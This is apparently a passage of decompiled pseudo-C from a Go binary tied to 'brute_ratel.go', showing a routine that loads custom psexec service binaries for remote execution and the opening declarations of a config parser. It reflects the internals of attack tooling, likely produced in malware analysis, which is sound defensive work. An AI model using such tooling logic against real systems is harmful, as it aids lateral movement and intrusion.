  __int64 v19; // rax
  __int64 v20; // rbx
  __int64 v21; // rcx
  __int64 v22; // rax
  __int64 v23; // rbx
  __int64 v24; // rcx
  __int64 v25; // [rsp+0h] [rbp-70h]
  __int64 v26; // [rsp+8h] [rbp-68h]
  __int64 v27; // [rsp+30h] [rbp-40h]
  __int64 v28; // [rsp+38h] [rbp-38h]
  __int64 v29; // [rsp+50h] [rbp-20h]
  _QWORD v30[2]; // [rsp+58h] [rbp-18h] BYREF
  __int64 v31; // [rsp+78h] [rbp+8h]
  _2__QWORDs v32; // 0:kr00_16.16
  _2__QWORDs v33; // 0:kr10_16.16
  _2__QWORDs v34; // 0:kr90_16.16
  _2__QWORDs v35; // 0:krA0_16.16
  _2__QWORDs v36; // 0:krB0_16.16
  _2__QWORDs v37; // 0:krC0_16.16
  _5__QWORDs File; // 0:kr20_40.40
  _5__QWORDs v39; // 0:kr68_40.40

  while ( (unsigned __int64)v30 <= *(_QWORD *)(v1 + 16) )
  {
    v31 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v31;
  }
  v29 = a1;
  v2 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, a1, &unk_84C120, 3);
  if ( *(RTYPE **)v2 == &RTYPE_string )
  {
    v5 = *(__int64 **)(v2 + 8);
    v6 = *v5;
    v7 = v5[1];
  }
  else
  {
    v7 = 0;
    v6 = 0;
  }
  if ( *(RTYPE **)v2 == &RTYPE_string )
  {
    v28 = v6;
    v26 = v7;
    File = os.ReadFile(v6, v7, v3, v4, &RTYPE_string);
    v19 = File._0;
    v20 = File._1;
    v21 = File._2;
    if ( File._3 != 0 )
    {
      v36 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(File._3 + 24LL))(File._4);
      *(_OWORD *)v30 = 0;
      v8 = runtime.convTstring(v36._0, v36._1);
      v30[0] = &RTYPE_string;
      v30[1] = v8;
      v32 = fmt.Sprintf("Error: psexec-x64 filepath cannot be read. %s", 45, v30, 1, 1);
      main.verbosity_logger(v32._0, v32._1);
      v19 = File._0;
      v21 = File._2;
      v20 = File._1;
    }
    qword_B59A98 = v20;
    qword_B59AA0 = v21;
    if ( dword_B89DB0 != 0 )
    {
      v9 = runtime.gcWriteBarrier2();
      *v9 = (void *)v19;
      v9[1] = (void *)qword_B59A90;
    }
    qword_B59A90 = v19;
    *(_OWORD *)v30 = 0;
    v10 = runtime.convTstring(v28, v26);
    v30[0] = &RTYPE_string;
    v30[1] = v10;
    v33 = fmt.Sprintf("Loaded custom service binary for psexec-x64 (%s)", 48, v30, 1, 1);
    main.verbosity_logger(v33._0, v33._1);
  }
  result = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v29, &unk_84C11D, 3);
  if ( *(RTYPE **)result == &RTYPE_string )
  {
    v13 = *(__int64 **)(result + 8);
    v14 = *v13;
    v15 = v13[1];
  }
  else
  {
    v15 = 0;
    v14 = 0;
  }
  if ( *(RTYPE **)result == &RTYPE_string )
  {
    v25 = v15;
    v27 = v14;
    v39 = os.ReadFile(v14, v15, v15, v12, v14);
    v22 = v39._0;
    v23 = v39._1;
    v24 = v39._2;
    if ( v39._3 != 0 )
    {
      v37 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v39._3 + 24LL))(v39._4);
      *(_OWORD *)v30 = 0;
      v16 = runtime.convTstring(v37._0, v37._1);
      v30[0] = &RTYPE_string;
      v30[1] = v16;
      v34 = fmt.Sprintf("Error: psexec-86 filepath cannot be read. %s", 44, v30, 1, 1);
      main.verbosity_logger(v34._0, v34._1);
      v22 = v39._0;
      v24 = v39._2;
      v23 = v39._1;
    }
    qword_B59AB8 = v23;
    qword_B59AC0 = v24;
    if ( dword_B89DB0 != 0 )
    {
      v17 = runtime.gcWriteBarrier2();
      *v17 = (void *)v22;
      v17[1] = (void *)qword_B59AB0;
    }
    qword_B59AB0 = v22;
    *(_OWORD *)v30 = 0;
    v18 = runtime.convTstring(v27, v25);
    v30[0] = &RTYPE_string;
    v30[1] = v18;
    v35 = fmt.Sprintf("Loaded custom service binary for psexec-x86 (%s)", 48, v30, 1, 1);
    return main.verbosity_logger(v35._0, v35._1);
  }
  return result;
}


/* ---- main.ratel_config_parser  @ ./brute_ratel.go:497  ---- */
// main.ratel_config_parser
__int64 __golang main.ratel_config_parser(__int64 a1)
{
  __int64 v1; // r14
  void **v2; // rdx
  void *v3; // r8
  void *v4; // rdx
  void **v5; // r9
  void **v6; // r11
  __int64 v7; // rax
  __int64 v8; // rax
  __int64 v9; // rdx
  __int64 v10; // rax
  __int64 v11; // rax
  __int64 v12; // rdx
  __int64 v13; // rax
  __int64 v14; // rcx
  __int64 v15; // rax
  __int64 v16; // rax
  double v17; // xmm0_8
  __int64 v18; // rax
  uint8 *v19; // rcx
  void **v20; // r11
  __int64 *v21; // rcx
  void **v22; // r11
  __int64 v23; // rcx
  __int64 v24; // rax
  __int64 v25; // rax
  __int64 *v26; // rcx
  __int64 v27; // rsi
  __int64 v28; // rdi
  __int64 v29; // rcx
  void **v30; // r11
  __int64 v31; // rax
  __int64 v32; // rax
  __int64 *v33; // rdx
  __int64 v34; // rdi
  __int64 v35; // r8
  __int64 v36; // rdx
  __int64 v37; // rax
  void *v38; // rax
  __int64 v39; // rbx
  __int64 v40; // rcx
  void **v41; // r11
  __int64 v42; // rax
  __int64 v43; // rax
  __int64 v44; // rdx
  __int64 v45; // rax
  __int64 v46; // rdi
  __int64 *v47; // rcx
  __int64 v48; // rsi
  __int64 v49; // rcx
  __int64 *v50; // rax
  void **v51; // r11
  __int64 v52; // rax
  void **v53; // rdx
  void *v54; // r8
  void *v55; // rdx
  void **v56; // r9
  void **v57; // r11
  __int64 v58; // rax
  __int64 v59; // rdx
  __int64 v60; // rax
  __int64 v61; // rdx
  __int64 v62; // rax
  __int64 v63; // rcx
  __int64 v64; // rax
  __int64 *v65; // rcx
  __int64 v66; // rsi
  __int64 v67; // rcx
  void **v68; // r11
  __int64 v69; // rax
  __int64 v70; // rax
  __int64 v71; // rax
  __int64 v72; // rax
  __int64 v73; // rsi
  __int64 v74; // r8
  uint8 *v75; // rsi
  void **v76; // r11
  __int64 v77; // rax
  __int64 v78; // rax
  __int64 *v79; // rsi
  void **v80; // r11
  __int64 v81; // rcx
  __int64 v82; // rax
  __int64 v83; // rax
  __int64 v84; // rdx
  __int64 v85; // rdx
  __int64 v86; // rdx
  __int64 v87; // rax
  __int64 v88; // rdx
  __int64 v89; // rcx
  __int64 v90; // rax
  __int64 v91; // rcx
  __int64 v92; // rax
  __int64 v93; // rcx
  __int64 v94; // rax
  __int64 v95; // rcx
  __int64 v96; // rax
  __int64 v97; // rcx
  __int64 v98; // rax
  __int64 v99; // rdx
  __int64 v100; // rax
  uint8 **v101; // r8
  uint8 *v102; // r9
  __int64 v103; // r8
  __int64 v104; // rax
  __int64 v105; // r8
  uint8 *v106; // r9
  __int64 v107; // r8
  bool v108; // zf
  uint8 *v109; // rdx
  void **v110; // r11
  void **v111; // r11
  __int64 v112; // rax
  __int64 v113; // rax
  __int64 v114; // rdx
  void **v115; // r11
  __int64 v116; // rdx
  __int64 v117; // rax
  unsigned __int8 v118; // r8
  __int64 v119; // rax
  unsigned __int8 v120; // r8
  __int64 v121; // rax
  __int64 *v122; // rcx
  __int64 v123; // rdi
  __int64 v124; // rcx
  bool v125; // zf
  _QWORD *v126; // rax
  void *v127; // r9
  _QWORD *v128; // rax
  void *v129; // rcx
  _QWORD *v130; // rax
  __int64 v131; // rdx
  void **v132; // r11
  _QWORD *v133; // rax
  __int64 v134; // rcx
  void **v135; // r11
  __int64 v136; // rax
  __int64 v137; // rax
  __int64 v138; // rax
  __int64 v139; // rax
  void *v140; // rdx
  void **v141; // rax
  void *v142; // rcx
  void **v143; // r11
  void **v144; // r8
  __int64 v145; // rcx
  __int64 v146; // rdi
  void **v147; // rax
  void *v148; // rcx
  void **v149; // r11
  __int64 v150; // rax
  void *v151; // rax
  void *v152; // rbx
  void *v153; // rcx
  void **v154; // rax
  void *v155; // rcx
  void **v156; // r11
  __int64 v157; // rcx
  __int64 v158; // rax
  __int64 v159; // rcx
  __int64 v160; // rdi
  __int64 *v161; // rdx
  __int64 v162; // r8
  __int64 v163; // rdx
  __int64 v164; // rax
  void *v165; // rsi
  __int64 v166; // r9
  void *v167; // r10
  void **v168; // rax
  void *v169; // rcx
  void **v170; // r11
  __int64 v171; // r11
  __int64 v172; // rax
  char *v173; // r13
  __int64 v174; // rax
  void *v175; // rbx
  void *v176; // rcx
  __int64 v177; // rax
  void **v178; // r11
  __int64 v179; // rax
  __int64 *v180; // rsi
  __int64 v181; // r8
  __int64 v182; // rsi
  __int64 v183; // rax
  char *v184; // rcx
  __int64 v185; // rax
  __int64 *v186; // rsi
  __int64 v187; // r8
  __int64 v188; // rsi
  __int64 v189; // rax
  __int64 v190; // rax
  __int64 *v191; // rsi
  __int64 v192; // r8
  __int64 v193; // rsi
  __int64 v194; // rax
  __int64 v195; // rax
  __int64 *v196; // rsi
  __int64 v197; // r8
  __int64 v198; // rsi
  __int64 v199; // rax
  __int64 v200; // rbx
  __int64 v201; // rdi
  __int64 v202; // r9
  __int64 v203; // r10
  __int64 v204; // r11
  __int64 v205; // r12
  __int64 v206; // rax
  __int64 *v207; // rsi
  __int64 v208; // r8
  __int64 v209; // rsi
  __int64 v210; // rax
  __int64 v211; // rax
  __int64 *v212; // rsi
  __int64 v213; // r8
  __int64 v214; // rsi
  __int64 v215; // rax
  __int64 v216; // rax
  __int64 *v217; // rsi
  __int64 v218; // r8
  __int64 v219; // rsi
  __int64 v220; // rax
  __int64 v221; // rax
  bool v222; // zf
  char v223; // r8
  __int64 v224; // rax
  __int64 v225; // rax
  unsigned __int8 v226; // r8
  bool v227; // zf
  char v228; // r9
  __int64 v229; // rax
  __int64 v230; // rax
  unsigned __int8 v231; // r8
  bool v232; // zf
  char v233; // r9
  __int64 v234; // rax
  __int64 v235; // rax
  unsigned __int8 v236; // r8
  bool v237; // zf
  char v238; // r9
  __int64 v239; // rax
  __int64 v240; // rax
  double v241; // xmm0_8
  __int64 v242; // r9
  __int64 v243; // rax
  __int64 v244; // rax
  double v245; // xmm0_8
  __int64 v246; // rsi
  __int64 v247; // rax
  __int64 v248; // rax
  double v249; // xmm0_8
  __int64 v250; // rsi
  __int64 v251; // rax
  __int64 v252; // rax
  double v253; // xmm0_8
  __int64 v254; // rsi
  __int64 v255; // rax
  __int64 v256; // rax
  __int64 *v257; // rsi
  __int64 v258; // r8
  __int64 v259; // rsi
  __int64 v260; // rax
  __int64 v261; // rax
  __int64 v262; // rcx
  __int64 v263; // rax
  __int64 *v264; // rsi
  __int64 v265; // r8
  __int64 v266; // rsi
  __int64 v267; // rax
  __int64 v268; // rax
  double v269; // xmm0_8
  __int64 v270; // rsi
  __int64 v271; // rax
  __int64 v272; // rdx
  __int64 v273; // rsi
  __int64 v274; // rax
  __int64 v275; // rdx
  __int64 v276; // rsi
  __int64 v277; // rax
  RTYPE **v278; // rax
  __int64 v279; // rsi
  void *v280; // r8
  __int64 v281; // rdx
  void *v282; // r9
  bool v283; // zf
  RTYPE *v284; // r11
  uintptr Size; // r12
  uintptr PtrBytes; // r11
  __int64 v287; // rax
  __int64 v288; // rax
  __int64 *v289; // rsi
  __int64 v290; // r8
  __int64 v291; // rsi
  __int64 v292; // rax
  __int64 *v293; // rsi
  __int64 v294; // r8
  __int64 v295; // rsi
  __int64 v296; // rax
  __int64 *v297; // rsi
  __int64 v298; // r8
  __int64 v299; // rsi
  __int64 v300; // rax
  __int64 *v301; // rsi
  __int64 v302; // r8
  __int64 v303; // rsi
  __int64 v304; // rax
  __int64 *v305; // rsi
  __int64 v306; // r8
  __int64 v307; // rsi
  __int64 v308; // rax
  __int64 *v309; // rsi
  __int64 v310; // r8
  __int64 v311; // rsi
  __int64 v312; // rax
  __int64 *v313; // rsi
  __int64 v314; // r8
  __int64 v315; // rsi
  __int64 v316; // rax
  __int64 *v317; // rsi
  __int64 v318; // r8
  __int64 v319; // rsi
  __int64 v320; // rax
  __int64 *v321; // rsi
  __int64 v322; // r8
  __int64 v323; // rsi
  __int64 v324; // rax
  __int64 *v325; // rsi
  __int64 v326; // r8
  __int64 v327; // rsi
  __int64 v328; // rax
  __int64 v329; // rsi
  __int64 v330; // rcx
  __int64 v331; // rax
  __int64 v332; // rax
  __int64 v333; // rax
  __int64 v334; // rax
  __int64 *v335; // rsi
  __int64 v336; // r8
  __int64 v337; // rsi
  __int64 v338; // rax
  __int64 *v339; // rsi
  __int64 v340; // r8
  __int64 v341; // rsi
  __int64 v342; // rax
  __int64 *v343; // rsi
  __int64 v344; // r8
  __int64 v345; // rsi
  __int64 v346; // rax
  __int64 *v347; // rsi
  __int64 v348; // r8
  __int64 v349; // rsi
  __int64 v350; // rax
  __int64 *v351; // rcx
  __int64 v352; // rdi
  __int64 v353; // rcx
  __int64 v354; // rax
  __int64 v355; // rbx
  __int64 v356; // rbx
  __int64 v357; // rcx
  __int64 v358; // rbx
  __int64 v359; // rcx
  __int64 *v360; // rdx
  __int64 v361; // rsi
  __int64 v362; // rdx
  bool v363; // zf
  __int64 v364; // rax
  _QWORD *v365; // rax
  __int64 v366; // rcx
  void **v367; // r11
  _QWORD *v368; // rax
  __int64 v369; // rdx
  void **v370; // r11
  _QWORD *v371; // rax
  __int64 v372; // rdx
  void **v373; // r11
  _QWORD *v374; // rax
  void *v375; // rsi
  _QWORD *v376; // rax
  __int64 v377; // rsi
  void **v378; // r11
  _QWORD *v379; // rax
  __int64 v380; // rsi
  void **v381; // r11
  _QWORD *v382; // rax
  void *v383; // rcx
  _QWORD *v384; // rax
  __int64 v385; // rdx
  void **v386; // r11
  _QWORD *v387; // rax
  void *v388; // rcx
  _QWORD *v389; // rax
  __int64 v390; // rdx
  void **v391; // r11
  _QWORD *v392; // rax
  __int64 v393; // rdx
  void **v394; // r11
  _QWORD *v395; // rax
  void *v396; // rcx
  _QWORD *v397; // rax
  __int64 v398; // rdx
  void **v399; // r11
  _QWORD *v400; // rax
  __int64 v401; // rdx
  void **v402; // r11
  _QWORD *v403; // rax
  __int64 v404; // rdx
  void **v405; // r11
  _QWORD *v406; // rax
  __int64 v407; // rdx
  void **v408; // r11
  _QWORD *v409; // rax
  __int64 v410; // rdx
  void **v411; // r11
  _QWORD *v412; // rax
  void *v413; // rdx
  void **v414; // r11
  _QWORD *v415; // rax
  void *v416; // rdx
  void **v417; // r11
  _QWORD *v418; // rax
  __int64 v419; // rcx
  void **v420; // r11
  _QWORD *v421; // rax
  __int64 v422; // rdx
  void **v423; // r11
  _QWORD *v424; // rax
  void *v425; // rsi
  _QWORD *v426; // rax
  void *v427; // rcx
  _QWORD *v428; // rax
  __int64 v429; // rdx
  void **v430; // r11
  _QWORD *v431; // rax
  void *v432; // rcx
  _QWORD *v433; // rax
  __int64 v434; // rdx
  void **v435; // r11
  _QWORD *v436; // rax
  __int64 v437; // rdx
  void **v438; // r11
  _QWORD *v439; // rax
  __int64 v440; // rdx
  void **v441; // r11
  _QWORD *v442; // rax
  __int64 v443; // rdx
  void **v444; // r11
  _QWORD *v445; // rax
  __int64 v446; // rdx
  void **v447; // r11
  _QWORD *v448; // rax
  __int64 v449; // rdx
  void **v450; // r11
  _QWORD *v451; // rax
  __int64 v452; // rdx
  void **v453; // r11
  _QWORD *v454; // rax
  __int64 v455; // rdx
  void **v456; // r11
  _QWORD *v457; // rax
  __int64 v458; // rdx
  void **v459; // r11
  _QWORD *v460; // rax
  __int64 v461; // rdx
  void **v462; // r11
  _QWORD *v463; // rax
  __int64 v464; // rdx
  void **v465; // r11
  _QWORD *v466; // rax
  __int64 v467; // rdx
  void **v468; // r11
  _QWORD *v469; // rax
  __int64 v470; // rdx
  void **v471; // r11
  _QWORD *v472; // rax
  __int64 v473; // rdx
  void **v474; // r11
  _QWORD *v475; // rax
  __int64 v476; // rdx
  void **v477; // r11
  _QWORD *v478; // rax
  __int64 v479; // rdx
  void **v480; // r11
  _QWORD *v481; // rax
  __int64 v482; // rdx
  void **v483; // r11
  _QWORD *v484; // rax
  __int64 v485; // rdx
  void **v486; // r11
  _QWORD *v487; // rax
  __int64 v488; // rdx
  void **v489; // r11
  _QWORD *v490; // rax
  __int64 v491; // rdx
  void **v492; // r11
  _QWORD *v493; // rax
  __int64 v494; // rdx
  void **v495; // r11
  _QWORD *v496; // rax
  __int64 v497; // rdx
  void **v498; // r11
  _QWORD *v499; // rax
  __int64 v500; // rdx
  void **v501; // r11
  _QWORD *v502; // rax
  __int64 v503; // rdx
  void **v504; // r11
  _QWORD *v505; // rax
  __int64 v506; // rdx
  void **v507; // r11
  _QWORD *v508; // rax
  __int64 v509; // rdx
  void **v510; // r11
  _QWORD *v511; // rax
  __int64 v512; // rdx
  void **v513; // r11
  _QWORD *v514; // rax
  __int64 v515; // rdx
  void **v516; // r11
  _QWORD *v517; // rax
  __int64 v518; // rdx
  void **v519; // r11
  _QWORD *v520; // rax
  __int64 v521; // rdx
  void **v522; // r11
  _QWORD *v523; // rax
  __int64 v524; // rdx
  void **v525; // r11
  _QWORD *v526; // rax
  __int64 v527; // rdx
  void **v528; // r11
  _QWORD *v529; // rax
  __int64 v530; // rdx
  void **v531; // r11
  _QWORD *v532; // rax
  __int64 v533; // rdx
  void **v534; // r11
  _QWORD *v535; // rax
  __int64 v536; // rdx
  void **v537; // r11
  _QWORD *v538; // rax
  __int64 v539; // rdx
  void **v540; // r11
  _QWORD *v541; // rax
  __int64 v542; // rdx
  void **v543; // r11
  _QWORD *v544; // rax
  __int64 v545; // rdx
  void **v546; // r11
  _QWORD *v547; // rax
  __int64 v548; // rdx
  void **v549; // r11
  _QWORD *v550; // rax
  __int64 v551; // rdx
  void **v552; // r11
  _QWORD *v553; // rax
  __int64 v554; // rdx
  void **v555; // r11
  _QWORD *v556; // rax
  __int64 v557; // rdx
  void **v558; // r11
  _QWORD *v559; // rax
  __int64 v560; // rdx
  void **v561; // r11
  _QWORD *v562; // rax
  __int64 v563; // rdx
  void **v564; // r11
  _QWORD *v565; // rax
  __int64 v566; // rdx
  void **v567; // r11
  _QWORD *v568; // rax
  __int64 v569; // rdx
  void **v570; // r11
  _QWORD *v571; // rax
  __int64 v572; // rdx
  void **v573; // r11
  _QWORD *v574; // rax
  __int64 v575; // rdx
  void **v576; // r11
  _QWORD *v577; // rax
  __int64 v578; // rdx
  void **v579; // r11
  _QWORD *v580; // rax
  _QWORD *v581; // rax
  __int64 v582; // rdx
  _QWORD *v583; // rax
  __int64 v584; // rdx
  void **v585; // r11
  _QWORD *v586; // rax
  void *v587; // rdx
  void **v588; // r11
  _QWORD *v589; // rax
  __int64 v590; // rsi
  void **v591; // r11
  _QWORD *v592; // rax
  __int64 v593; // rcx
  void **v594; // r11
  void *v595; // rdx
  void **v596; // r11
  uint8 *v597; // rdx
  void **v598; // r11
  _QWORD *v599; // rax
  __int64 v600; // rcx
  void **v601; // r11
  _QWORD *v602; // rax
  __int64 v603; // rdx
  void **v604; // r11
  _QWORD *v605; // rax
  __int64 v606; // rdx
  void **v607; // r11
  _QWORD *v608; // rax
  void *v609; // rsi
  _QWORD *v610; // rax
  __int64 v611; // rsi
  void **v612; // r11
  _QWORD *v613; // rax
  __int64 v614; // rsi
  void **v615; // r11
  _QWORD *v616; // rax
  void *v617; // rcx
  _QWORD *v618; // rax
  __int64 v619; // rdx
  void **v620; // r11
  _QWORD *v621; // rax
  void *v622; // rcx
  _QWORD *v623; // rax
  __int64 v624; // rdx
  void **v625; // r11
  _QWORD *v626; // rax
  __int64 v627; // rdx
  void **v628; // r11
  _QWORD *v629; // rax
  __int64 v630; // rdx
  void **v631; // r11
  _QWORD *v632; // rax
  __int64 v633; // rdx
  void **v634; // r11
  _QWORD *v635; // rax
  __int64 v636; // rdx
  void **v637; // r11
  _QWORD *v638; // rax
  __int64 v639; // rdx
  void **v640; // r11
  _QWORD *v641; // rax
  void *v642; // rcx
  _QWORD *v643; // rax
  __int64 v644; // rdx
  void **v645; // r11
  _QWORD *v646; // rax
  __int64 v647; // rdx
  void **v648; // r11
  _QWORD *v649; // rax
  __int64 v650; // rdx
  void **v651; // r11
  _QWORD *v652; // rax
  __int64 v653; // rdx
  void **v654; // r11
  _QWORD *v655; // rax
  __int64 v656; // rdx
  void **v657; // r11
  _QWORD *v658; // rax
  void *v659; // rdx
  void **v660; // r11
  _QWORD *v661; // rax
  __int64 v662; // rdx
  void **v663; // r11
  _QWORD *v664; // rax
  void *v665; // rsi
  _QWORD *v666; // rax
  void *v667; // rsi
  _QWORD *v668; // rax
  void *v669; // rcx
  _QWORD *v670; // rax
  __int64 v671; // rdx
  void **v672; // r11
  _QWORD *v673; // rax
  void *v674; // rcx
  _QWORD *v675; // rax
  __int64 v676; // rdx
  void **v677; // r11
  _QWORD *v678; // rax
  __int64 v679; // rdx
  void **v680; // r11
  _QWORD *v681; // rax
  __int64 v682; // rdx
  void **v683; // r11
  _QWORD *v684; // rax
  __int64 v685; // rdx
  void **v686; // r11
  _QWORD *v687; // rax
  __int64 v688; // rdx
  void **v689; // r11
  _QWORD *v690; // rax
  __int64 v691; // rdx
  void **v692; // r11
  _QWORD *v693; // rax
  __int64 v694; // rdx
  void **v695; // r11
  _QWORD *v696; // rax
  __int64 v697; // rdx
  void **v698; // r11
  _QWORD *v699; // rax
  __int64 v700; // rdx
  void **v701; // r11
  _QWORD *v702; // rax
  __int64 v703; // rdx
  void **v704; // r11
  _QWORD *v705; // rax
  __int64 v706; // rdx
  void **v707; // r11
  _QWORD *v708; // rax
  __int64 v709; // rdx
  void **v710; // r11
  _QWORD *v711; // rax
  __int64 v712; // rdx
  void **v713; // r11
  _QWORD *v714; // rax
  __int64 v715; // rdx
  void **v716; // r11
  _QWORD *v717; // rax
  __int64 v718; // rdx
  void **v719; // r11
  _QWORD *v720; // rax
  __int64 v721; // rdx
  void **v722; // r11
  _QWORD *v723; // rax
  __int64 v724; // rdx
  void **v725; // r11
  _QWORD *v726; // rax
  __int64 v727; // rdx
  void **v728; // r11
  _QWORD *v729; // rax
  __int64 v730; // rdx
  void **v731; // r11
  _QWORD *v732; // rax
  __int64 v733; // rdx
  void **v734; // r11
  _QWORD *v735; // rax
  __int64 v736; // rdx
  void **v737; // r11
  _QWORD *v738; // rax
  __int64 v739; // rdx
  void **v740; // r11
  _QWORD *v741; // rax
  __int64 v742; // rdx
  void **v743; // r11
  _QWORD *v744; // rax
  __int64 v745; // rdx
  void **v746; // r11
  _QWORD *v747; // rax
  __int64 v748; // rdx
  void **v749; // r11
  _QWORD *v750; // rax
  __int64 v751; // rdx
  void **v752; // r11
  _QWORD *v753; // rax
  __int64 v754; // rdx
  void **v755; // r11
  _QWORD *v756; // rax
  __int64 v757; // rdx
  void **v758; // r11
  _QWORD *v759; // rax
  __int64 v760; // rdx
  void **v761; // r11
  _QWORD *v762; // rax
  __int64 v763; // rdx
  void **v764; // r11
  _QWORD *v765; // rax
  __int64 v766; // rdx
  void **v767; // r11
  _QWORD *v768; // rax
  __int64 v769; // rdx
  void **v770; // r11
  _QWORD *v771; // rax
  __int64 v772; // rdx
  void **v773; // r11
  _QWORD *v774; // rax
  __int64 v775; // rdx
  void **v776; // r11
  _QWORD *v777; // rax
  __int64 v778; // rdx
  void **v779; // r11
  _QWORD *v780; // rax
  __int64 v781; // rdx
  void **v782; // r11
  _QWORD *v783; // rax
  __int64 v784; // rdx
  void **v785; // r11
  _QWORD *v786; // rax
  __int64 v787; // rdx
  void **v788; // r11
  _QWORD *v789; // rax
  __int64 v790; // rdx
  void **v791; // r11
  _QWORD *v792; // rax
  __int64 v793; // rdx
  void **v794; // r11
  _QWORD *v795; // rax
  __int64 v796; // rdx
  void **v797; // r11
  _QWORD *v798; // rax
  _QWORD *v799; // rax
  __int64 v800; // rdx
  _QWORD *v801; // rax
  __int64 v802; // rdx
  void **v803; // r11
  _QWORD *v804; // rax
  __int64 v805; // rdx
  void **v806; // r11
  _QWORD *v807; // rax
  __int64 v808; // rdx
  void **v809; // r11
  _QWORD *v810; // rax
  void *v811; // rdx
  void **v812; // r11
  _QWORD *v813; // rax
  __int64 v814; // rsi
  void **v815; // r11
  _QWORD *v816; // rax
  __int64 v817; // rcx
  void **v818; // r11
  void *v819; // rdx
  void **v820; // r11
  __int64 v821; // rcx
  __int64 v822; // rax
  __int64 v823; // rax
  _QWORD *v824; // rax
  void *v825; // rcx
  void **v826; // r11
  __int64 v827; // rax
  void *v828; // rax
  void *v829; // rbx
  void *v830; // rcx
  void **v831; // rax
  void *v832; // rcx
  void **v833; // r11
  __int64 v834; // rcx
  __int64 v835; // rax
  char **v836; // rsi
  char *v837; // r10
  __int64 v838; // rsi
  void **v839; // rax
  bool v840; // zf
  char *v841; // rcx
  void **v842; // r11
  __int64 v843; // rax
  void **v844; // rdi
  void *v845; // rdx
  void **v846; // r8
  RTYPE *v847; // rcx
  void **v848; // r11
  void *v849; // rdx
  void *v850; // rsi
  void **v851; // rdi
  void **v852; // r11
  __int64 v853; // rax
  __int64 v854; // rbx
  __int64 result; // rax
  unsigned __int8 v856; // [rsp+50h] [rbp-540h]
  unsigned __int8 v857; // [rsp+51h] [rbp-53Fh]
  char v858; // [rsp+52h] [rbp-53Eh]
  unsigned __int8 v859; // [rsp+52h] [rbp-53Eh]
  char v860; // [rsp+55h] [rbp-53Bh]
  unsigned __int8 v861; // [rsp+55h] [rbp-53Bh]
  char v862; // [rsp+56h] [rbp-53Ah]
  unsigned __int8 v863; // [rsp+56h] [rbp-53Ah]
  char v864; // [rsp+57h] [rbp-539h]
  unsigned __int8 v865; // [rsp+57h] [rbp-539h]
  RTYPE *v866; // [rsp+58h] [rbp-538h]
  RTYPE *v867; // [rsp+60h] [rbp-530h]
  __int64 v868; // [rsp+68h] [rbp-528h]
  __int64 v869; // [rsp+70h] [rbp-520h]
  __int64 v870; // [rsp+78h] [rbp-518h]
  __int64 v871; // [rsp+80h] [rbp-510h]
  __int64 v872; // [rsp+88h] [rbp-508h]
  __int64 v873; // [rsp+90h] [rbp-500h] BYREF
  __int64 v874; // [rsp+98h] [rbp-4F8h]
  void *v875; // [rsp+A0h] [rbp-4F0h]
  void *v876; // [rsp+A8h] [rbp-4E8h]
  __int64 v877; // [rsp+B0h] [rbp-4E0h]
  __int64 v878; // [rsp+B8h] [rbp-4D8h]
  __int64 v879; // [rsp+C0h] [rbp-4D0h]
  __int64 v880; // [rsp+C8h] [rbp-4C8h]
  __int64 v881; // [rsp+D0h] [rbp-4C0h]
  void *v882; // [rsp+D8h] [rbp-4B8h]
  void *v883; // [rsp+E0h] [rbp-4B0h]
  void *v884; // [rsp+E8h] [rbp-4A8h]
  void *v885; // [rsp+F0h] [rbp-4A0h]
  __int64 v886; // [rsp+F8h] [rbp-498h]
  __int64 v887; // [rsp+100h] [rbp-490h]
  __int64 v888; // [rsp+108h] [rbp-488h]
  __int64 v889; // [rsp+110h] [rbp-480h]
  __int64 v890; // [rsp+118h] [rbp-478h]
  __int64 v891; // [rsp+120h] [rbp-470h]
  __int64 v892; // [rsp+128h] [rbp-468h]
  __int64 v893; // [rsp+130h] [rbp-460h]
  __int64 v894; // [rsp+138h] [rbp-458h]
  __int64 v895; // [rsp+140h] [rbp-450h]
  __int64 v896; // [rsp+148h] [rbp-448h]
  __int64 v897; // [rsp+150h] [rbp-440h]
  __int64 v898; // [rsp+158h] [rbp-438h]
  __int64 v899; // [rsp+160h] [rbp-430h]
  __int64 v900; // [rsp+168h] [rbp-428h]
  __int64 v901; // [rsp+170h] [rbp-420h]
  __int64 v902; // [rsp+178h] [rbp-418h]
  __int64 v903; // [rsp+180h] [rbp-410h]
  __int64 v904; // [rsp+188h] [rbp-408h]
  __int64 v905; // [rsp+190h] [rbp-400h]
  __int64 v906; // [rsp+198h] [rbp-3F8h]
  __int64 v907; // [rsp+1A0h] [rbp-3F0h]
  __int64 v908; // [rsp+1A8h] [rbp-3E8h]
  __int64 v909; // [rsp+1B0h] [rbp-3E0h]
  __int64 v910; // [rsp+1B8h] [rbp-3D8h]
  __int64 v911; // [rsp+1C0h] [rbp-3D0h]
  __int64 v912; // [rsp+1C8h] [rbp-3C8h]
  __int64 v913; // [rsp+1D0h] [rbp-3C0h]
  __int64 v914; // [rsp+1D8h] [rbp-3B8h]
  __int64 v915; // [rsp+1E0h] [rbp-3B0h]
  uintptr v916; // [rsp+1E8h] [rbp-3A8h]
  __int64 v917; // [rsp+1F0h] [rbp-3A0h]
  __int64 v918; // [rsp+1F8h] [rbp-398h]
  __int64 v919; // [rsp+200h] [rbp-390h]
  __int64 v920; // [rsp+208h] [rbp-388h]
  __int64 v921; // [rsp+210h] [rbp-380h]
  __int64 v922; // [rsp+218h] [rbp-378h]
  __int64 v923; // [rsp+220h] [rbp-370h]
  __int64 v924; // [rsp+228h] [rbp-368h]
  __int64 v925; // [rsp+230h] [rbp-360h]
  __int64 v926; // [rsp+238h] [rbp-358h]
  void *v927; // [rsp+240h] [rbp-350h]
  RTYPE *v928; // [rsp+248h] [rbp-348h]
  RTYPE *v929; // [rsp+250h] [rbp-340h]
  __int64 v930; // [rsp+258h] [rbp-338h]
  __int64 v931; // [rsp+260h] [rbp-330h]
  __int64 v932; // [rsp+268h] [rbp-328h]
  __int64 v933; // [rsp+270h] [rbp-320h]
  void *v934; // [rsp+278h] [rbp-318h]
  __int64 v935; // [rsp+280h] [rbp-310h]
  __int64 v936; // [rsp+288h] [rbp-308h]
  __int64 v937; // [rsp+290h] [rbp-300h]
  __int64 v938; // [rsp+298h] [rbp-2F8h]
  uint8 *v939; // [rsp+2A0h] [rbp-2F0h]
  __int64 v940; // [rsp+2A8h] [rbp-2E8h]
